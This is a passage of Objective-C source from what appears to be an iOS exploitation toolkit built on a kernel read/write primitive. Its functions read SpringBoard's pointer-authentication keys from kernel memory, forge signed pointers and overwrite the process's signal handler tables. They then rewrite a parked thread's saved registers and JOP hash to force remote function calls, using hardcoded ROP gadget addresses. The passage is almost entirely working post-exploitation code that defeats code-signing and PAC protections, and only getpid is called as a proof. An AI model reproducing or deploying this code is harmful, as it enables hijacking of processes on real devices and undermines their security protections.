        if (error && !*error) *error = RCError(210,
            [NSString stringWithFormat:
                @"%@ identity mismatch expected=0x%016llx live=0x%016llx name=%s",
                label, expectedProc, liveProc, name]);
        return NO;
    }
    return YES;
}

static __attribute__((unused)) BOOL
RCRetiredSignalSavedStateJOPGetpidProbe(krw_log_block_t logger,
                                        NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(209,
            @"saved-state signal call requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 8,
        RCHostWindowSeconds = 8,
    };
    const int kickSignal = SIGALRM;
    const int parkSignal = SIGUSR2;
    const uint32_t kickBit = UINT32_C(1) << (kickSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = kickBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner actionSigner, stateSigner;
    RCInitializePACSigner(&actionSigner);
    RCInitializePACSigner(&stateSigner);
    struct sigaction oldLocalAction = {0};
    BOOL localActionInstalled = NO, sessionOpen = NO;
    BOOL parkDeliveryMayHaveOccurred = NO;
    BOOL targetParked = NO, released = NO, passed = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, firstThread = 0;
    uint64_t parkedThread = 0, parkedState = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetPause = 0, targetGetpid = 0, targetTrampoline = 0;
    uint64_t signedPause = 0, signedGetpid = 0;
    uint64_t originalX16 = 0, originalX17 = 0, originalJOPHash = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0, parkedCount = 0;
    RCDuoSavedStateHead parkedHead = {0};
    RCDuoSavedStateTail parkedTail = {0};
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(210,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"saved-state signal bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"saved-state target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(targetTask + o->task_threads, &firstThread,
                       &operationError, @"saved-state first thread") ||
        !RCRead64(firstThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"saved-state target ROP key") ||
        !RCRead64(firstThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"saved-state target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(211,
            @"saved-state target validation failed");
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(kickSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"local SIGALRM probe failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t localTrampolineRaw = 0;
    if (!RCRead64(selfProc + o->proc_sigacts +
                      RCSignalTrampolineOffset +
                      kickSignal * sizeof(uint64_t),
                  &localTrampolineRaw, &operationError,
                  @"saved-state local signal trampoline")) goto cleanup;
    if (sigaction(kickSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"local SIGALRM probe restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t localPause = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t localGetpid = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    uint64_t localTrampoline = localTrampolineRaw & kDuoUserVAMask;
    intptr_t pauseSlide = 0, getpidSlide = 0, trampolineSlide = 0;
    uint32_t targetSlide = 0;
    if (!localPause || !localGetpid || !localTrampoline ||
        !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress(
            (const void *)(uintptr_t)localTrampoline, &trampolineSlide) ||
        pauseSlide < 0 || pauseSlide != getpidSlide ||
        pauseSlide != trampolineSlide ||
        (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"saved-state target shared-cache slide")) {
        if (!operationError) operationError = RCError(212,
            @"saved-state shared-cache translation failed");
        goto cleanup;
    }
    targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    targetGetpid = localGetpid - (uint64_t)getpidSlide + targetSlide;
    targetTrampoline = localTrampoline - (uint64_t)trampolineSlide +
        targetSlide;
    if (!targetPause || targetPause > kDuoUserVAMask ||
        !targetGetpid || targetGetpid > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask) {
        operationError = RCError(212,
            @"translated signal call addresses were invalid");
        goto cleanup;
    }

    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &actionSigner, &operationError) ||
        !RCExecutePACSigner(&actionSigner,
                            targetPause, 0, targetGetpid, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&actionSigner);
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &stateSigner, &operationError)) goto cleanup;

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + kickSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalTrampolineOffset +
        kickSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalCatchMaskOffset +
        (kickSignal & ~1) * sizeof(uint32_t);
    fieldAddress[5] = targetSigacts + RCSignalCatchMaskOffset +
        (parkSignal & ~1) * sizeof(uint32_t);
    fieldAddress[6] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[7] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"saved-state signal field %u", index])) {
            goto cleanup;
        }
    }
    if (originalField[0] || originalField[1] ||
        originalField[2] || originalField[3] ||
        (originalField[6] & ((uint64_t)signalBits << 32)) != 0 ||
        ((uint32_t)originalField[7] & signalBits) != 0) {
        operationError = RCError(213,
            @"SpringBoard SIGALRM/SIGUSR2 state was already occupied");
        goto cleanup;
    }
    armedField[0] = signedGetpid;
    armedField[1] = signedPause;
    armedField[2] = targetTrampoline;
    armedField[3] = targetTrampoline;
    armedField[4] = originalField[4] &
        (kickSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    armedField[5] = originalField[5] &
        (parkSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    armedField[6] = originalField[6] &
        ~((uint64_t)signalBits << 32);
    armedField[7] = originalField[7] | signalBits;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"saved-state arm field %u", index])) {
            goto cleanup;
        }
        writtenFields = index + 1;
    }
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-state-arm")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE PARK_READY pid=%d host_signal=%d window_s=%d pause=0x%016llx trampoline=0x%016llx",
        targetPID, parkSignal, RCHostWindowSeconds, targetPause,
        targetTrampoline);
    sleep(RCHostWindowSeconds);
    parkDeliveryMayHaveOccurred = YES;

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"park window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"saved-state parked first thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t stateAddress = 0, nextThread = 0;
        RCDuoSavedStateHead stateHead = {0};
        RCDuoSavedStateTail stateTail = {0};
        if (RCReadSavedStateSparse(currentThread, &stateAddress,
                                   &stateHead, &stateTail, NULL,
                                   @"saved-state parked candidate")) {
            uint64_t pc = stateTail.pc & kDuoUserVAMask;
            uint64_t lr = stateTail.lr & kDuoUserVAMask;
            RCLog(logger,
                @"RC DUO SIGNAL_STATE PARK_SAMPLE thread=0x%016llx pc=0x%016llx lr=0x%016llx",
                currentThread, pc, lr);
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                ++parkedCount;
                parkedThread = currentThread;
                parkedState = stateAddress;
                parkedHead = stateHead;
                parkedTail = stateTail;
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"saved-state parked next thread") ||
            nextThread == listHead || nextThread == currentThread) break;
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(215, [NSString stringWithFormat:
            @"expected one parked signal thread, found %u", parkedCount]);
        goto cleanup;
    }
    targetParked = YES;
    uint64_t parkedRopKey = 0, parkedJopKey = 0;
    if (!RCRead64(parkedThread + o->thread_rop_pid, &parkedRopKey,
                  &operationError, @"parked thread ROP key") ||
        !RCRead64(parkedThread + o->thread_jop_pid, &parkedJopKey,
                  &operationError, @"parked thread JOP key") ||
        parkedRopKey != targetRopKey || parkedJopKey != targetJopKey ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[16]),
                  &originalX16, &operationError,
                  @"parked saved-state x16") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[17]),
                  &originalX17, &operationError,
                  @"parked saved-state x17") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, jophash),
                  &originalJOPHash, &operationError,
                  @"parked saved-state JOP hash")) {
        if (!operationError) operationError = RCError(216,
            @"parked thread key/state validation failed");
        goto cleanup;
    }

    RCDuoJOPHashInputs originalHashInputs = {
        /* thread_machine_user_state is a tagged access pointer.  The signing
         * routine receives the canonical ARM_SAVED_STATE64 pointer in x0. */
        .savedState = RCCanonicalize(parkedState),
        .pc = parkedTail.pc,
        .cpsr = parkedTail.cpsr,
        .lr = parkedTail.lr,
        .x16 = originalX16,
        .x17 = originalX17,
    };
    RCDuoJOPHashInputs callHashInputs = originalHashInputs;
    callHashInputs.pc = targetGetpid;
    callHashInputs.lr = targetPause;
    uint64_t signedCanaryFirst = 0, signedCanarySecond = 0;
    uint64_t computedOriginalHash = 0, callJOPHash = 0;
    if (!RCComputePACAndJOPHashes(
            &stateSigner,
            UINT64_C(0x401), UINT64_C(0x7481000000000000),
            UINT64_C(0x501), UINT64_C(0x77d3000000000000),
            &originalHashInputs, &callHashInputs,
            &signedCanaryFirst, &signedCanarySecond,
            &computedOriginalHash, &callJOPHash,
            &operationError) ||
        computedOriginalHash != originalJOPHash) {
        RCLog(logger,
            @"RC DUO SIGNAL_STATE HASH_MISMATCH access_state=0x%016llx canonical_state=0x%016llx pc=0x%016llx cpsr=0x%08llx lr=0x%016llx x16=0x%016llx x17=0x%016llx stored=0x%016llx computed=0x%016llx",
            parkedState, originalHashInputs.savedState,
            originalHashInputs.pc, originalHashInputs.cpsr,
            originalHashInputs.lr, originalHashInputs.x16,
            originalHashInputs.x17, originalJOPHash,
            computedOriginalHash);
        if (!operationError) operationError = RCError(217,
            @"parked saved-state JOP preflight did not match");
        goto cleanup;
    }
    if (!RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, pc),
            targetGetpid, &operationError,
            @"signal-state getpid pc") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, lr),
            targetPause, &operationError,
            @"signal-state getpid lr") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, jophash),
            callJOPHash, &operationError,
            @"signal-state getpid JOP hash") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-state-call")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE CALL_READY pid=%d host_signal=%d window_s=%d thread=0x%016llx state=0x%016llx pc=0x%016llx lr=0x%016llx hash=0x%016llx",
        targetPID, kickSignal, RCHostWindowSeconds, parkedThread,
        parkedState, targetGetpid, targetPause, callJOPHash);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"call window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t resultState = 0;
    RCDuoSavedStateHead resultHead = {0};
    RCDuoSavedStateTail resultTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &resultState,
                                &resultHead, &resultTail,
                                &operationError,
                                @"saved-state getpid result") ||
        resultState != parkedState ||
        (!(((resultTail.pc & kDuoUserVAMask) >= targetPause &&
            (resultTail.pc & kDuoUserVAMask) < targetPause + 0x200) ||
           ((resultTail.lr & kDuoUserVAMask) >= targetPause &&
            (resultTail.lr & kDuoUserVAMask) < targetPause + 0x200))) ||
        (pid_t)resultHead.x0 != targetPID) {
        if (!operationError) operationError = RCError(219,
            [NSString stringWithFormat:
                @"saved-state getpid did not repark with pid %d: state=0x%016llx pc=0x%016llx x0=0x%016llx",
                targetPID, resultState, resultTail.pc, resultHead.x0]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_STATE CALL_RESULT function=getpid value=%llu expected=%d reparked=1",
        resultHead.x0, targetPID);

    if (!RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[0]),
            parkedHead.x0, &operationError,
            @"signal-state restore x0") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[16]),
            originalX16, &operationError,
            @"signal-state restore x16") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[17]),
            originalX17, &operationError,
            @"signal-state restore x17") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, lr),
            parkedTail.lr, &operationError,
            @"signal-state restore lr") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, pc),
            parkedTail.pc, &operationError,
            @"signal-state restore pc") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, jophash),
            originalJOPHash, &operationError,
            @"signal-state restore JOP hash") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-state-release")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE RELEASE_READY pid=%d host_signal=%d window_s=%d restored_pc=0x%016llx restored_lr=0x%016llx",
        targetPID, kickSignal, RCHostWindowSeconds,
        parkedTail.pc, parkedTail.lr);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"release window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t releasedState = 0;
    RCDuoSavedStateHead releasedHead = {0};
    RCDuoSavedStateTail releasedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &releasedState,
                                &releasedHead, &releasedTail,
                                &operationError,
                                @"saved-state released thread")) {
        goto cleanup;
    }
    uint64_t releasedPC = releasedTail.pc & kDuoUserVAMask;
    uint64_t releasedLR = releasedTail.lr & kDuoUserVAMask;
    released = !((releasedPC >= targetPause &&
                  releasedPC < targetPause + 0x200) ||
                 (releasedLR >= targetPause &&
                  releasedLR < targetPause + 0x200));
    if (!released) {
        operationError = RCError(221,
            @"saved-state thread remained parked after release kick");
        goto cleanup;
    }
    for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
        if (!RCWriteSavedStateWord(fieldAddress[index],
                                   originalField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"saved-state restore field %d",
                                       index])) goto cleanup;
    }
    writtenFields = 0;
    targetParked = NO;
    passed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE PASS function=getpid pid=%d released=1 fields_restored=1",
        targetPID);

cleanup:
    if (localActionInstalled)
        (void)sigaction(kickSignal, &oldLocalAction, NULL);
    if (MACH_PORT_VALID(actionSigner.thread) ||
        actionSigner.cooperativeCreated)
        RCDestroyPACSigner(&actionSigner);
    if (MACH_PORT_VALID(stateSigner.thread) ||
        stateSigner.cooperativeCreated)
        RCDestroyPACSigner(&stateSigner);
    if (writtenFields) {
        BOOL sameTarget = RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc, NULL,
            @"cleanup");
        if (!sameTarget) {
            writtenFields = 0;
        } else if ((!parkDeliveryMayHaveOccurred && !targetParked) ||
                   released) {
            BOOL restored = YES;
            for (int index = (int)writtenFields - 1;
                 index >= 0; --index) {
                restored = RCWriteSavedStateWord(
                    fieldAddress[index], originalField[index], NULL,
                    @"saved-state cleanup signal field") && restored;
            }
            if (restored) writtenFields = 0;
        } else {
            RCLog(logger,
                @"RC DUO SIGNAL_STATE RETAINED parked=%d delivery_ambiguous=%d fields=%u restart_required=1",
                targetParked, !targetParked, writtenFields);
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"saved-state signal bulk cleanup failed");
    }
    RCLog(logger,
        @"RC DUO SIGNAL_STATE SUMMARY result=%@ elapsed_ms=%.3f parked=%d released=%d fields_pending=%u error=%@",
        passed ? @"PASS" : @"FAIL",
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        targetParked, released, writtenFields,
        operationError.localizedDescription ?: @"none");
    if (!passed && error) *error = operationError ?: RCError(222,
        @"saved-state signal getpid proof failed");
    return passed && writtenFields == 0;
}

BOOL krw_duo_signal_saved_state_getpid_probe(krw_log_block_t logger,
                                               NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(209,
            @"signal-frame call requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 10,
        RCHostWindowSeconds = 8,
        RCStoreCrashGraceUsec = 2000000,
        RCSigtrampAuthenticatedCallOffset = 0x34,
        /* The signal frame starts at an address that is 8 mod 16, so the
         * 16-byte-aligned mcontext follows the 0x38-byte ucontext directly.
         * arm_thread_state64.pc is then 0x110 bytes into that mcontext. */
        RCSignalContextPCOffset = 0x148,
    };
    /* Exact libsystem_pthread interior leaf: STR X10,[X9]; RET.  X9/X10 are
     * outside the saved-state JOP hash (which binds X16/X17) and signal
     * delivery leaves them as interrupted registers. */
    const uint64_t unslidStoreX10ToX9 = UINT64_C(0x1805382cc);
    const uint64_t unslidReparkPause = UINT64_C(0x187e66c54);
    const int gateSignal = SIGALRM;
    const int releaseSignal = SIGUSR1;
    const int parkSignal = SIGUSR2;
    const uint32_t gateBit = UINT32_C(1) << (gateSignal - 1);
    const uint32_t releaseBit = UINT32_C(1) << (releaseSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = gateBit | releaseBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner signer;
    RCDuoPACSigner storeSigner;
    RCInitializePACSigner(&signer);
    RCInitializePACSigner(&storeSigner);
    BOOL storeRepark = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-signal-frame-store-repark"];
    struct sigaction oldLocalAction = {0};
    BOOL localActionInstalled = NO, sessionOpen = NO;
    BOOL parkDeliveryMayHaveOccurred = NO;
    BOOL targetParked = NO, released = NO, passed = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, firstThread = 0;
    RCDuoProcBSDInfo initialIdentity = {0};
    const RCDuoProcBSDInfo *expectedIdentity = NULL;
    uint64_t parkedThread = 0, parkedState = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetPause = 0, targetGetpid = 0, targetTrampoline = 0;
    uint64_t targetStore = 0, targetRepark = 0;
    uint64_t signedPause = 0, signedGetpid = 0, signedStore = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    uint64_t outerX4 = 0, outerX5 = 0, outerX8 = 0;
    uint64_t outerX19 = 0, outerX20 = 0, outerX21 = 0;
    uint64_t nestedX4 = 0, nestedX5 = 0, nestedX8 = 0;
    uint64_t nestedX19 = 0, nestedX20 = 0, nestedX21 = 0;
    unsigned writtenFields = 0, parkedCount = 0;
    RCDuoSavedStateHead parkedHead = {0};
    RCDuoSavedStateTail parkedTail = {0};
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(210,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"signal-frame bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal-frame target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(targetTask + o->task_threads, &firstThread,
                       &operationError, @"signal-frame first thread") ||
        !RCRead64(firstThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"signal-frame target ROP key") ||
        !RCRead64(firstThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"signal-frame target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(211,
            @"signal-frame target validation failed");
        goto cleanup;
    }
    int identityError = 0;
    if (RCReadProcessIdentity(targetPID, &initialIdentity,
                              &identityError)) {
        if (!RCProcessIdentityIsLiveSpringBoard(&initialIdentity, NULL)) {
            operationError = RCError(211,
                @"signal-frame target process identity did not match SpringBoard");
            goto cleanup;
        }
        expectedIdentity = &initialIdentity;
    } else if (!RCVerifyLiveSpringBoardIdentity(
                   targetPID, NULL, &operationError,
                   @"signal-frame initial")) {
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(gateSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"local SIGALRM probe failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t localTrampolineRaw = 0;
    if (!RCRead64(selfProc + o->proc_sigacts +
                      RCSignalTrampolineOffset +
                      gateSignal * sizeof(uint64_t),
                  &localTrampolineRaw, &operationError,
                  @"signal-frame local trampoline")) goto cleanup;
    if (sigaction(gateSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"local SIGALRM probe restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t localPause = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t localGetpid = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    uint64_t localTrampoline = localTrampolineRaw & kDuoUserVAMask;
    intptr_t pauseSlide = 0, getpidSlide = 0, trampolineSlide = 0;
    uint32_t targetSlide = 0;
    if (!localPause || !localGetpid || !localTrampoline ||
        !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress(
            (const void *)(uintptr_t)localTrampoline, &trampolineSlide) ||
        pauseSlide < 0 || pauseSlide != getpidSlide ||
        pauseSlide != trampolineSlide ||
        (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"signal-frame target cache slide")) {
        if (!operationError) operationError = RCError(212,
            @"signal-frame shared-cache translation failed");
        goto cleanup;
    }
    targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    targetGetpid = localGetpid - (uint64_t)getpidSlide + targetSlide;
    targetTrampoline = localTrampoline - (uint64_t)trampolineSlide +
        targetSlide;
    targetStore = unslidStoreX10ToX9 + targetSlide;
    targetRepark = unslidReparkPause + targetSlide;
    uint64_t targetAuthenticatedCall = targetTrampoline +
        RCSigtrampAuthenticatedCallOffset;
    if (!targetPause || targetPause > kDuoUserVAMask ||
        !targetGetpid || targetGetpid > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask ||
        !targetStore || targetStore > kDuoUserVAMask ||
        !targetRepark || targetRepark > kDuoUserVAMask ||
        targetAuthenticatedCall > kDuoUserVAMask) {
        operationError = RCError(212,
            @"translated signal-frame addresses were invalid");
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &signer, &operationError) ||
        !RCExecutePACSigner(&signer,
                            targetPause, 0, targetGetpid, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&signer);
    if (storeRepark) {
        uint64_t signedUnused = 0;
        if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                                &storeSigner, &operationError) ||
            !RCExecutePACSigner(&storeSigner,
                                targetStore, 0, targetGetpid, 0,
                                &signedStore, &signedUnused,
                                &operationError)) goto cleanup;
        RCDestroyPACSigner(&storeSigner);
    }

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + gateSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + releaseSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        gateSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalTrampolineOffset +
        releaseSignal * sizeof(uint64_t);
    fieldAddress[5] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[6] = targetSigacts + RCSignalCatchMaskOffset +
        (gateSignal & ~1) * sizeof(uint32_t);
    fieldAddress[7] = targetSigacts + RCSignalCatchMaskOffset +
        (releaseSignal & ~1) * sizeof(uint32_t);
    fieldAddress[8] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[9] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"signal-frame field %u", index])) goto cleanup;
    }
    if (originalField[0] || originalField[1] || originalField[2] ||
        originalField[3] || originalField[4] || originalField[5] ||
        (originalField[8] & ((uint64_t)signalBits << 32)) != 0 ||
        ((uint32_t)originalField[9] & signalBits) != 0) {
        operationError = RCError(213,
            @"SpringBoard signal-frame slots were already occupied");
        goto cleanup;
    }
    armedField[0] = signedPause;
    /* Keep a valid returning action until the exact destination is known. */
    armedField[1] = signedGetpid;
    armedField[2] = signedPause;
    armedField[3] = targetTrampoline;
    armedField[4] = targetTrampoline;
    armedField[5] = targetTrampoline;
    armedField[6] = originalField[6] &
        (gateSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    /* SIGUSR1/SIGUSR2 share this aligned pair; clear both action masks. */
    armedField[7] = 0;
    armedField[8] = originalField[8] &
        ~((uint64_t)signalBits << 32);
    armedField[9] = originalField[9] | signalBits;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal-frame arm field %u",
                                       index])) goto cleanup;
        writtenFields = index + 1;
    }
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-frame-arm")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME PARK_READY pid=%d host_signal=%d window_s=%d pause=0x%016llx trampoline=0x%016llx",
        targetPID, parkSignal, RCHostWindowSeconds, targetPause,
        targetTrampoline);
    parkDeliveryMayHaveOccurred = YES;
    BOOL outerObserved = NO;
